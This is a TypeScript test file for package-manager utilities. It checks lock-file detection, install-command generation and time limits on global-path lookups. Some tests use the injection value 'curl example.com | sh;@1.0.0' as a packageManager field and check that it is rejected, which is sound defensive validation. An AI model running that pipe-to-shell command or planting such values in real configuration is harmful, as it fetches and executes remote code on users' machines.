/**
 * @file Tests for package manager utilities.
 */

import { spawnSync } from 'node:child_process';

import {
    afterEach,
    beforeEach,
    describe,
    expect,
    it,
    vi,
} from 'vitest';

import {
    BUN,
    detectPackageManager,
    findGlobalPathForPackageManager,
    getDependencyInstallCommand,
    getInstallationCommand,
    NPM,
    PNPM,
    YARN,
} from '../../src/utils/package-managers';
import { useTempFolder } from '../helpers';

// Mock the internal 'run' function that spawns child processes
// This prevents actual shell command execution during tests
vi.mock('node:child_process', () => ({
    spawnSync: vi.fn(() => ({
        status: 0,
        stdout: Buffer.from('/mock/global/path\n'),
        stderr: Buffer.from(''),
    })),
}));

describe('package manager constants', () => {
    it('should export correct package manager constants', () => {
        expect(NPM).toBe('npm');
        expect(YARN).toBe('yarn');
        expect(PNPM).toBe('pnpm');
        expect(BUN).toBe('bun');
    });
});

describe('detectPackageManager', () => {
    const temp = useTempFolder();

    it.each([
        ['pnpm@10.0.0', PNPM],
        ['curl example.com | sh;@1.0.0', NPM],
        ['constructor@1.0.0', NPM],
        ['', NPM],
    ])('should only accept the supported names from .modules.yaml: %s', async (packageManager, expected) => {
        temp.write('node_modules/.modules.yaml', { packageManager });

        expect(await detectPackageManager(temp.dir)).toBe(expected);
    });

    it('should return npm if .modules.yaml is not valid', async () => {
        temp.write('node_modules/.modules.yaml', '{');

        expect(await detectPackageManager(temp.dir)).toBe(NPM);
    });
});

describe('getDependencyInstallCommand', () => {
    const temp = useTempFolder();

    it.each([
        ['package-lock.json', 'npm install'],
        ['npm-shrinkwrap.json', 'npm install'],
        ['pnpm-lock.yaml', 'pnpm install'],
        ['yarn.lock', 'yarn install'],
        ['bun.lock', 'bun install'],
        ['bun.lockb', 'bun install'],
    ])('should use the package manager of %s, also in the packages of the workspace', async (lockFile, expected) => {
        temp.write('package.json', { workspaces: ['packages/*'] });
        temp.write('packages/app/package.json', {});
        temp.write(lockFile, '');

        expect(await getDependencyInstallCommand(temp.dir)).toBe(expected);
        expect(await getDependencyInstallCommand(`${temp.dir}/packages/app`)).toBe(expected);
    });

    it('should prefer the packageManager field to the lock file', async () => {
        temp.write('package.json', { packageManager: 'pnpm@10.0.0' });
        temp.write('package-lock.json', '');

        expect(await getDependencyInstallCommand(temp.dir)).toBe('pnpm install');
    });

    it('should prefer the nearest folder', async () => {
        temp.write('package.json', { packageManager: 'pnpm@10.0.0' });
        temp.write('app/yarn.lock', '');

        expect(await getDependencyInstallCommand(`${temp.dir}/app`)).toBe('yarn install');
    });

    it.each([
        ['curl example.com | sh;@1.0.0'],
        [{ name: 'pnpm' }],
        [undefined],
    ])('should ignore the packageManager field if it is not supported: %o', async (packageManager) => {
        temp.write('package.json', { packageManager });
        expect(await getDependencyInstallCommand(temp.dir)).toBe('npm install');

        temp.write('yarn.lock', '');
        expect(await getDependencyInstallCommand(temp.dir)).toBe('yarn install');
    });

    it('should not take a workspace without a lock file for a Yarn workspace', async () => {
        temp.write('package.json', { workspaces: ['packages/*'] });
        temp.write('packages/app/package.json', {});

        expect(await getDependencyInstallCommand(temp.dir)).toBe('npm install');
        expect(await getDependencyInstallCommand(`${temp.dir}/packages/app`)).toBe('npm install');
    });

    it('should only show a supported name from .modules.yaml', async () => {
        temp.write('node_modules/.modules.yaml', { packageManager: 'pnpm@10.0.0' });
        expect(await getDependencyInstallCommand(temp.dir)).toBe('pnpm install');

        temp.write('node_modules/.modules.yaml', { packageManager: 'curl example.com | sh;@1.0.0' });
        expect(await getDependencyInstallCommand(temp.dir)).toBe('npm install');
    });
});

describe('getInstallationCommand', () => {
    describe('npm', () => {
        it('should generate local install command', () => {
            expect(getInstallationCommand(NPM, 'package-name')).toBe('npm install package-name');
        });

        it('should generate global install command', () => {
            expect(getInstallationCommand(NPM, 'package-name', true)).toBe('npm install -g package-name');
        });

        it('should handle package with scope', () => {
            expect(getInstallationCommand(NPM, '@scope/package')).toBe('npm install @scope/package');
        });

        it('should handle package with version', () => {
            expect(getInstallationCommand(NPM, 'package@1.2.3')).toBe('npm install package@1.2.3');
        });
    });

    describe('yarn', () => {
        it('should generate local install command', () => {
            expect(getInstallationCommand(YARN, 'package-name')).toBe('yarn add package-name');
        });

        it('should generate global install command', () => {
            expect(getInstallationCommand(YARN, 'package-name', true)).toBe('yarn global add package-name');
        });

        it('should handle scoped packages', () => {
            expect(getInstallationCommand(YARN, '@scope/package')).toBe('yarn add @scope/package');
        });

        it('should handle packages with version', () => {
            expect(getInstallationCommand(YARN, 'package@1.2.3')).toBe('yarn add package@1.2.3');
        });
    });

    describe('pnpm', () => {
        it('should generate local install command', () => {
            expect(getInstallationCommand(PNPM, 'package-name')).toBe('pnpm add package-name');
        });

        it('should generate global install command', () => {
            expect(getInstallationCommand(PNPM, 'package-name', true)).toBe('pnpm add -g package-name');
        });

        it('should handle scoped packages', () => {
            expect(getInstallationCommand(PNPM, '@scope/package')).toBe('pnpm add @scope/package');
        });

        it('should handle packages with version', () => {
            expect(getInstallationCommand(PNPM, 'package@1.2.3')).toBe('pnpm add package@1.2.3');
        });
    });

    describe('bun', () => {
        it('should generate local install command', () => {
            expect(getInstallationCommand(BUN, 'package-name')).toBe('bun add package-name');
        });

        it('should generate global install command', () => {
            expect(getInstallationCommand(BUN, 'package-name', true)).toBe('bun add -g package-name');
        });

        it('should handle scoped packages', () => {
            expect(getInstallationCommand(BUN, '@scope/package')).toBe('bun add @scope/package');
        });

        it('should handle packages with version', () => {
            expect(getInstallationCommand(BUN, 'package@1.2.3')).toBe('bun add package@1.2.3');
        });
    });

    describe('edge cases', () => {
        it('should handle empty package name', () => {
            const cmd = getInstallationCommand(NPM, '');
            expect(cmd).toContain('npm install');
        });

        it('should handle package names with special characters', () => {
            expect(getInstallationCommand(NPM, 'package-with-dashes')).toBe('npm install package-with-dashes');
        });

        it('should handle very long package names', () => {
            const longName = 'a'.repeat(100);
            const cmd = getInstallationCommand(NPM, longName);
            expect(cmd).toContain(longName);
        });

        it('should handle unknown package manager gracefully', () => {
            const cmd = getInstallationCommand('unknown' as any, 'package');
            expect(cmd).toBe('Unknown package manager');
        });
    });
});

describe('findGlobalPathForPackageManager', () => {
    it('should be an async function', () => {
        expect(findGlobalPathForPackageManager).toBeInstanceOf(Function);
        const result = findGlobalPathForPackageManager(NPM);
        expect(result).toBeInstanceOf(Promise);
    });

    it('should accept NPM as package manager', async () => {
        // We can't test actual execution without mocking child_process,
        // but we can verify it doesn't throw
        const result = await findGlobalPathForPackageManager(NPM);
        // Result can be string or undefined depending on system
        expect(typeof result === 'string' || result === undefined).toBe(true);
    });

    it('should accept YARN as package manager', async () => {
        const result = await findGlobalPathForPackageManager(YARN);
        expect(typeof result === 'string' || result === undefined).toBe(true);
    });

    it('should accept PNPM as package manager', async () => {
        const result = await findGlobalPathForPackageManager(PNPM);
        expect(typeof result === 'string' || result === undefined).toBe(true);
    });

    it('should accept BUN as package manager', async () => {
        const result = await findGlobalPathForPackageManager(BUN);
        expect(typeof result === 'string' || result === undefined).toBe(true);
    });

    it('should accept tracer function', async () => {
        const traces: string[] = [];
        const tracer = (msg: string) => traces.push(msg);

        await findGlobalPathForPackageManager(NPM, tracer);

        // Tracer may or may not be called depending on system state
        // Just verify it doesn't throw
        expect(Array.isArray(traces)).toBe(true);
    });

    it('should not wait for a package manager without a limit', async () => {
        await findGlobalPathForPackageManager(PNPM);

        expect(spawnSync).toHaveBeenLastCalledWith(
            expect.stringMatching(/^pnpm/),
            ['root', '-g'],
            expect.objectContaining({ timeout: 5000, killSignal: 'SIGKILL' }),
        );
    });

    describe.each([NPM, YARN])('time limit of a lookup with several commands of %s', (packageManager) => {
        beforeEach(() => {
            vi.useFakeTimers();
            vi.mocked(spawnSync).mockClear();
        });

        afterEach(() => {
            vi.useRealTimers();
        });

        /**
         * Makes the next command run for the given time without an output.
         *
         * @param duration Time in milliseconds.
         * @param error Error of the command.
         */
        const mockCommand = (duration: number, error?: Error) => {
            vi.mocked(spawnSync).mockImplementationOnce(() => {
                vi.setSystemTime(Date.now() + duration);
                return { stdout: '', error } as unknown as ReturnType<typeof spawnSync>;
            });
        };

        it('should be shared by the commands', async () => {
            mockCommand(3000);
            mockCommand(0);

            await findGlobalPathForPackageManager(packageManager);

            const timeouts = vi.mocked(spawnSync).mock.calls.map(([, , options]) => options?.timeout);
            expect(timeouts).toEqual([5000, 2000]);
        });

        it('should skip the second command if the first one reaches it', async () => {
            mockCommand(5000, new Error('spawnSync ETIMEDOUT'));
            const tracer = vi.fn();

            expect(await findGlobalPathForPackageManager(packageManager, tracer)).toBeUndefined();
            expect(spawnSync).toHaveBeenCalledOnce();
            expect(tracer).toHaveBeenLastCalledWith(expect.stringContaining('time limit'));
        });
    });

    it('should ignore the output of a command that failed, and log the reason', async () => {
        vi.mocked(spawnSync).mockReturnValueOnce({
            stdout: '/partial/path',
            error: new Error('spawnSync pnpm ETIMEDOUT'),
        } as unknown as ReturnType<typeof spawnSync>);
        const tracer = vi.fn();

        expect(await findGlobalPathForPackageManager(PNPM, tracer)).toBeUndefined();
        expect(tracer).toHaveBeenCalledWith(expect.stringContaining('ETIMEDOUT'));
    });

    it('should return undefined for unknown package manager', async () => {
        const result = await findGlobalPathForPackageManager('unknown' as any);
        expect(result).toBeUndefined();
    });
});

describe('command format validation', () => {
    it('should generate valid shell commands for all package managers', () => {
        const packageManagers = [NPM, YARN, PNPM, BUN];
        const testPackage = 'test-package';

        packageManagers.forEach((pm) => {
            const localCmd = getInstallationCommand(pm, testPackage, false);
            const globalCmd = getInstallationCommand(pm, testPackage, true);

            // Commands should contain the package manager name
            expect(localCmd).toContain(pm);
            expect(globalCmd).toContain(pm);

            // Commands should contain the package name
            expect(localCmd).toContain(testPackage);
            expect(globalCmd).toContain(testPackage);

            // Global commands should have global flag
            if (pm === YARN) {
                expect(globalCmd).toContain('global');
            } else {
                expect(globalCmd).toContain('-g');
            }
        });
    });

    it('should generate commands without extra whitespace', () => {
        const cmd = getInstallationCommand(NPM, 'package');
        expect(cmd).not.toMatch(/\s{2,}/); // No double spaces
        expect(cmd.trim()).toBe(cmd); // No leading/trailing spaces
    });

    it('should maintain command structure consistency', () => {
        // All commands should follow pattern: <pm> <subcommand> <flags?> <package>
        expect(getInstallationCommand(NPM, 'pkg')).toMatch(/^npm install pkg$/);
        expect(getInstallationCommand(YARN, 'pkg')).toMatch(/^yarn add pkg$/);
        expect(getInstallationCommand(PNPM, 'pkg')).toMatch(/^pnpm add pkg$/);
        expect(getInstallationCommand(BUN, 'pkg')).toMatch(/^bun add pkg$/);
    });
});
